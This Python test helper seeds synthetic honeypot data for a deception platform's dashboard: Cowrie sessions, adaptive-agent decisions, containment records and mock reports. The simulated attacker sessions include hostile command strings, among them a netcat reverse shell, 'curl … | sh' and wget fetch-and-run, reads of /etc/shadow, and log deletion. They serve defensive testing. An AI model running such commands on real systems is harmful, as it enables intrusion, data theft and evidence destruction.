"""Phase 16: the fake AI Core API of the dashboard tests and the source of the mock fixtures [SIM].

``seed`` builds a platform database (through the real schema and the real follower), a Safety Guard store and two report
files, all synthetic and deterministic; ``serve`` puts the real read API (``ai_core.api.server``) in front of them, so the
dashboard sees exactly the shapes it will see live. ``record`` walks that API and writes ``dashboard/mock/fixtures.json``:

    python -m tests.phase16_helpers            # rewrite the fixtures (a test fails when they are stale)
"""
from __future__ import annotations

import base64
import json
import random
import tempfile
import threading
from contextlib import contextmanager
from datetime import datetime, timedelta, timezone
from pathlib import Path

from ai_core.api.server import ApiContext, make_server
from ai_core.normalizer.follower import LogFollower
from ai_core.persistence import connect, init_schema
from safety_guard.store import GuardStore
from tests.conftest import line, make_event

ROOT = Path(__file__).resolve().parents[1]
FIXTURES = ROOT / "dashboard" / "mock" / "fixtures.json"
T0 = datetime(2026, 12, 1, 10, 0, 0, tzinfo=timezone.utc)
STATE_V, REWARD_V = "cdp-adaptive-state-v1", "cdp-adaptive-reward-v2"
SHA = {"table": "ab" * 32, "config": "985bd78ca8dab484e6aa59bb3d6b90694e120b994a4c092f3f97128d178b15cc",
       "payload": "cd" * 32, "agent_config": "2f2368680b09" + "ef" * 26}
POLICY = {"version": "cdp-permitted-actions-v1", "valid": True, "sha256": "dfa410c5259324a7fe5cb8ee049d1e3e567119029d77f961abff85506f8acbc2",   # the live shape: a document, not a string
          "source": "deploy/policy/permitted_actions.json", "reason": None, "delay_budget_ms": 90000,
          "permitted": {"SAFE": list(range(9)), "RISKY": list(range(9))}, "permitted_when_risk_unknown": list(range(9)),
          "switch_limit": {"min_commands_between_changes": 2, "min_seconds_between_changes": 5.0}}
COMPONENTS = ("novelty", "engagement", "ioc", "dwell", "switch_cost", "action_failure", "inconsistency")
PROFILE_OF = {1: "SAFE_BASELINE", 2: "PROFILE_A", 3: "PROFILE_B", 4: "PROFILE_C", 5: "PROFILE_D", 6: "PROFILE_E",
              7: "PROFILE_F", 8: "PROFILE_G"}
RID = "11111111-2222-4333-8444-555555555555"   # the one seeded report
A, B, C, D, E = "a1f0c3d2b9e1", "b2e7d1c4a8f3", "c3d9e2f5b7a0", "d4a1f6b8c2e9", "e5b2a7c9d1f4"   # the named sessions


def did_of(sid: str, n: int) -> str:
    return f"dec-{sid}-{n}"


def ts(seconds: float) -> str:
    return (T0 + timedelta(seconds=seconds)).strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def _events(sid, start, commands, *, closed_after=None, deception=(), src="10.77.10.20"):
    out = [make_event(sid, "cowrie.session.connect", ts(start), src), make_event(
        sid, "cowrie.login.success", ts(start + 1), src, username="root", password="REDACTED")]
    for i, cmd in enumerate(commands):
        out.append(make_event(sid, "cowrie.command.input", ts(start + 3 + 4 * i), src, input=cmd))
    for at, kind, extra in deception:
        out.append(make_event(sid, "cdp.deception." + kind, ts(start + at), src, extension_version="cdp-cowrie-ext-v3", **extra))
    if closed_after is not None:
        out.append(make_event(sid, "cowrie.session.closed", ts(start + closed_after), src, duration=closed_after))
    return out


def _decision(conn, sid, n, start, *, kind, mode, selected, state_id, permitted, result=None, code=None, explored=0,
              eps=0.2, submitted=True, applied=None, effect=None, first=None, features=None):
    did = did_of(sid, n)
    f = features or {"stage": "RECON", "tempo": "INTERACTIVE_LIKE", "last_reaction": "PROGRESSED", "engaged": "NO",
                     "profile_family": "BASELINE", "risk": "SAFE"}
    q = [round(0.1 * ((state_id + a) % 7) - 0.2, 2) for a in range(9)]
    conn.execute("INSERT INTO adaptive_decisions VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                 (did, f"step-{sid}-{n}", sid, kind, mode, "agent", STATE_V, state_id, json.dumps(f),
                  json.dumps({"stage": "no payload indicator seen"}), json.dumps(permitted), 1, selected, int(explored),
                  eps, json.dumps(q), int(submitted), PROFILE_OF.get(selected), SHA["table"], SHA["config"],
                  ts(start + 0.4), ts(start + 0.9), ts(applied) if applied else None, ts(effect) if effect else None,
                  ts(first) if first else None))
    if result:
        conn.execute("INSERT INTO action_results VALUES (?,?,?,?,?,?)",
                     (did, sid, result, code, json.dumps({"status": result, "result_code": code}), ts(start + 1.4)))
    return did


def _transition(conn, did, sid, at, *, selected, executed, result, comps, terminal=0, reason=None, state_id=12, updates=1):
    comps = {c: float(comps.get(c, 0.0)) for c in COMPONENTS}
    conn.execute("INSERT INTO adaptive_transitions VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                 (did, sid, None, state_id, selected, executed, result, round(sum(comps.values()), 4), json.dumps(comps),
                  json.dumps(["window_closed"]), REWARD_V, SHA["config"], None if terminal else state_id + 1, terminal,
                  reason, 0.0, 0.0, 0.1, 0.9, 1, 4, updates, ts(at)))


def seed(tmp: Path) -> ApiContext:
    tmp.mkdir(parents=True, exist_ok=True)
    rng = random.Random(16)
    ev = []
    ev += _events(A, 0, ["uname -a", "cat /etc/passwd", "wget http://198.51.100.7/x.sh", "chmod +x x.sh", "./x.sh"], closed_after=40,
                  deception=[(3.5, "profile_applied", {"profile": "PROFILE_D", "previous_profile": "PROFILE_A", "action_id": 5, "decision_id": did_of(A, 1)}),
                             (8, "decoy_access", {"profile": "PROFILE_D", "decoy_id": "d-aws-creds", "path": "/root/.aws/credentials", "operation": "read"}),
                             (14, "profile_applied", {"profile": "PROFILE_B", "previous_profile": "PROFILE_D", "action_id": 3, "decision_id": did_of(A, 3)}),
                             (15, "download_simulated", {"profile": "PROFILE_B", "tool": "wget", "url": "http://198.51.100.7/x.sh", "host": "198.51.100.7", "path": "x.sh", "size": 2048}),
                             (21, "inconsistency", {"profile": "PROFILE_B", "command_class": "network", "previous_profile": "PROFILE_D"})])
    ev += _events(B, 100, ["id", "ls /tmp", "ps aux"], closed_after=30)
    ev += _events(C, 200, ["cat /etc/shadow", "nc 203.0.113.50 4444 -e /bin/sh", "curl http://203.0.113.50/b | sh"])
    ev += _events(D, 300, ["whoami", "ls -la /var/www"])
    ev += _events(E, 400, ["rm -rf /var/log", "history -c", "crontab -l"], deception=[(3.5, "profile_applied", {"profile": "PROFILE_F", "previous_profile": "PROFILE_A", "action_id": 7, "decision_id": did_of(E, 1)})])
    sims = [f"f{i:011x}" for i in range(1, 25)]
    for i, sid in enumerate(sims):
        ev += _events(sid, 1000 + 60 * i, ["id", "uname -a", "ls"][: 1 + i % 3], closed_after=20 + i)
    log = tmp / "cowrie.json"
    log.write_bytes(b"".join(line(e) for e in sorted(ev, key=lambda e: e["timestamp"])))
    conn = connect(tmp / "platform.sqlite3")
    init_schema(conn)
    LogFollower(conn, log).replay()

    full = list(range(9))
    d1 = _decision(conn, A, 1, 3, kind="opening", mode="act-learn", selected=5, state_id=12, permitted=full, explored=1,
                   result="applied", applied=4.3, effect=4.5, first=7)
    d2 = _decision(conn, A, 2, 11, kind="command", mode="act-learn", selected=3, state_id=48, permitted=[0], eps=0.2,
                   result="failed", code="switch_limit", features={"stage": "PAYLOAD", "tempo": "AUTOMATED_LIKE", "last_reaction": "PROGRESSED", "engaged": "YES", "profile_family": "LURE", "risk": "RISKY"})
    d3 = _decision(conn, A, 3, 14, kind="command", mode="act-learn", selected=3, state_id=61, permitted=full, applied=15.3, result="applied", effect=15.5, first=16,
                   features={"stage": "PAYLOAD", "tempo": "AUTOMATED_LIKE", "last_reaction": "PROGRESSED", "engaged": "YES", "profile_family": "LURE", "risk": "RISKY"})
    _decision(conn, A, 4, 22, kind="command", mode="act-learn", selected=6, state_id=77, permitted=full)             # accepted, no final result
    _transition(conn, d1, A, 11, selected=5, executed=5, result="applied", comps={"novelty": 1.6, "engagement": 2.0, "dwell": 0.4, "switch_cost": -0.25}, state_id=12, updates=1)
    _transition(conn, d2, A, 14, selected=3, executed=0, result="failed", comps={"action_failure": -1.0, "novelty": 0.8}, state_id=48, updates=2)
    _transition(conn, d3, A, 22, selected=3, executed=3, result="applied", comps={"novelty": 0.8, "ioc": 2.0, "inconsistency": -1.0, "switch_cost": -0.25}, state_id=61, updates=3)
    for n, (start, sel) in enumerate([(103, 5), (111, 5)], 1):
        _decision(conn, B, n, start, kind="opening" if n == 1 else "command", mode="shadow", selected=sel, state_id=9 + n, permitted=full, submitted=False)
    _decision(conn, C, 1, 203, kind="opening", mode="act-frozen", selected=1, state_id=30, permitted=full, result="applied", applied=204.3, effect=204.5, first=207)
    _decision(conn, D, 1, 303, kind="opening", mode="act-learn", selected=0, state_id=3, permitted=full)
    _decision(conn, E, 1, 403, kind="opening", mode="act-learn", selected=7, state_id=20, permitted=full, result="applied", applied=404.3, effect=404.5, first=407)
    for i, sid in enumerate(sims):
        start = 1000 + 60 * i
        action = rng.choice([0, 2, 3, 5, 6, 8] if i < 8 else [3, 5, 6, 8, 3, 5])
        eng = rng.choice([0, 0, 1, 2]) if action in (3, 5, 6, 8) else 0
        comps = {"novelty": 0.8 * rng.randint(0, 3), "engagement": 2.0 * eng, "ioc": float(rng.randint(0, 2)),
                 "dwell": 0.5 * rng.random(), "inconsistency": -1.0 if rng.random() < 0.1 else 0.0}
        did = _decision(conn, sid, 1, start + 3, kind="opening", mode="act-learn", selected=action, state_id=10 + i,
                        permitted=full, result="applied" if action else None, applied=start + 4.3, effect=start + 4.5, first=start + 6)
        _transition(conn, did, sid, start + 20, selected=action, executed=action, result="applied" if action else "noop",
                    comps=comps, terminal=1, reason="session_closed", state_id=10 + i, updates=4 + i)
    for n, (reason, updates, states, episodes) in enumerate([("schedule", 24, 20, 8), ("schedule", 27, 24, 24)], 1):
        conn.execute("INSERT INTO agent_checkpoints(reason, path, file_sha256, payload_sha256, config_sha256, agent_config_sha256, "
                     "updates, states, episodes, created_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
                     (reason, f"adaptive/checkpoints/20261201T10{n:02d}00Z-{SHA['payload'][:12]}.json", "11" * 32, SHA["payload"],
                      SHA["config"], SHA["agent_config"], updates, states, episodes, ts(1500 + 100 * n)))
    conn.commit()
    for sid, method, status, labels, at in [(A, "rule_fallback", "degraded", ["Discovery", "Execution"], 30), (B, "rule_fallback", "degraded", ["Discovery"], 120),
                                            (C, "rule_fallback", "degraded", ["Discovery", "Execution"], 230), (E, "rule_fallback", "degraded", ["Defense Evasion"], 430),
                                            (sims[0], "distilbert", "ok", ["Discovery", "Harmless"], 1030), (sims[1], "distilbert", "ok", ["Harmless"], 1090),
                                            (sims[2], "distilbert", "uncertain", [], 1150)]:
        conn.execute("INSERT INTO predictions VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                     (f"cls-{sid}", sid, 5, "checkpoint_15", method, status, json.dumps(labels), 21, 0,
                      json.dumps({"status": status, "method": method, "predicted_labels": labels}), ts(at)))
    conn.commit()
    conn.close()

    guard = GuardStore(tmp / "guard.sqlite3")
    for sid, ip, block, disc, ok, detail in [(C, "10.77.10.20", "failed", "verified", False, {"reason": "egress tool use", "block": {"code": "executor_unreachable", "detail": "firewall executor did not answer"}}),
                                             (E, "10.77.10.20", "verified", "verified", True, {"reason": "destructive command", "block": {"code": None, "verified": True}})]:
        guard.record({"request_id": f"req-{sid}", "session_id": sid, "source_ip": ip, "trigger_id": "T-EGRESS" if sid == C else "T-DESTRUCT", "origin": "rule", "mode": "enforce",
                      "block_status": "pending", "disconnect_status": "pending", "verified": False, "evidence_event_uids": [], "detail": detail, "created_at": ts(210 if sid == C else 410)})
        guard.update(sid, block_status=block, disconnect_status=disc, verified=ok, completed_at=ts(212 if sid == C else 412), detail_json=detail)
    reports = tmp / "reports"
    reports.mkdir(exist_ok=True)
    rid = RID
    (reports / f"{rid}.stix.json").write_text(json.dumps({"type": "bundle", "id": "bundle--mock", "objects": []}))
    (reports / f"{rid}.pdf").write_bytes(b"%PDF-1.4\n% mock report [SIM]\n%%EOF\n")
    conn = connect(tmp / "platform.sqlite3")
    conn.execute("INSERT INTO reports(report_id, session_id, content_sha256, stix_path, pdf_path, stix_sha256, pdf_sha256, created_at) VALUES (?,?,?,?,?,?,?,?)", (rid, A, "aa" * 32, f"{rid}.stix.json", f"{rid}.pdf", "bb" * 32, "cc" * 32, ts(60)))
    conn.commit()
    conn.close()

    agent = {"mode": "act-learn", "policy": "agent", "learning": True, "versions": {"state": STATE_V, "reward": REWARD_V, "actions": "cdp-actions-v2", "table": "cdp-adaptive-qtable-v1"},
             "config_sha256": SHA["config"], "agent_config_sha256": SHA["agent_config"], "checkpoint_every": 200, "qtable_path": "/state/adaptive/qtable.json",
             "qtable_loaded_sha256": SHA["table"], "qtable_payload_sha256": SHA["payload"], "epsilon": 0.2, "updates": 27, "states_reached": 24,
             "active_episodes": 2, "queue_depth": 0, "controller_health_ok": True, "controller_policy": POLICY,
             "counters": {"decisions_act-learn": 33, "transitions": 27, "episodes": 24, "queued": 31, "result_applied": 28, "result_failed": 1}}
    status = {"service": "ai-core", "orchestrator_mode": "act-learn", "requested_mode": "act-learn", "reports_enabled": True, "agent": agent,
              "classifier_mode": "rule_fallback", "classifier": {"mode": "rule_fallback"}, "controller_status": "ok", "pipeline": {"pipeline_version": "cdp-pipeline-v2", "mode": "act-learn", "policy": "agent"}}
    return ApiContext(tmp / "platform.sqlite3", report_dir=reports, guard_db_path=tmp / "guard.sqlite3", status_provider=lambda: status)


@contextmanager
def serve(ctx: ApiContext):
    srv = make_server(ctx, "127.0.0.1", 0)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    try:
        yield f"http://127.0.0.1:{srv.server_address[1]}"
    finally:
        srv.shutdown()


def record(url: str) -> dict:
    from dashboard.api_client import AiCoreClient
    c = AiCoreClient(url, token="", mock=False)
    sessions = c.sessions(limit=1000)
    reports = c.reports(limit=1000)
    f = {"health": c.health(), "status": c.status(), "agent_status": c.agent_status(), "agent_learning": c.agent_learning(limit=1000),
         "sessions": sessions, "predictions": c.predictions(limit=1000), "detections": c.detections(limit=1000), "transitions": c.agent_transitions(limit=1000),
         "containments": c.containments(), "reports": reports, "session": {}, "decisions": {}, "events": {},
         "downloads": {r["report_id"]: {k: base64.b64encode(c.report_file(r["report_id"], k)).decode() for k in ("pdf", "stix")} for r in reports}}
    for s in sessions:
        sid = s["session_id"]
        f["session"][sid], f["decisions"][sid], f["events"][sid] = c.session(sid), c.decisions(sid), c.events(sid, limit=1000)
    return f


# ---- D-430: a signed-in test client --------------------------------------------------------------------------------
TEST_PASSWORD = "synthetic-test-passphrase-d430"     # a made-up value for these tests only, never a real credential


def signed_in(client=None, state_dir=None, **kw):
    """A Flask test client of the dashboard, signed in as the administrator through the real sign-in form. The account
    lives in ``state_dir`` (a new temporary folder, removed at exit, when omitted) with a cheap scrypt cost."""
    import atexit
    import re
    import shutil
    from dashboard import auth
    from dashboard.app import create_app
    d = Path(state_dir) if state_dir else Path(tempfile.mkdtemp(prefix="cdp-dash-"))
    if not state_dir:
        atexit.register(shutil.rmtree, d, True)
    store = auth.AccountStore(d, n=2 ** 10)
    store.setup()
    store.set_password(TEST_PASSWORD)
    web = create_app(client, store=store, **kw).test_client()
    token = re.search(r'name="csrf" value="([^"]+)"', web.get("/login").get_data(as_text=True)).group(1)
    resp = web.post("/login", data={"csrf": token, "username": "admin", "password": TEST_PASSWORD})
    assert resp.status_code == 302, resp.status_code
    return web


def fixtures_text() -> str:
    with tempfile.TemporaryDirectory() as d, serve(seed(Path(d))) as url:
        return json.dumps(record(url), indent=1, sort_keys=True) + "\n"


if __name__ == "__main__":
    FIXTURES.parent.mkdir(parents=True, exist_ok=True)
    FIXTURES.write_text(fixtures_text())
    print(f"wrote {FIXTURES.relative_to(ROOT)}")
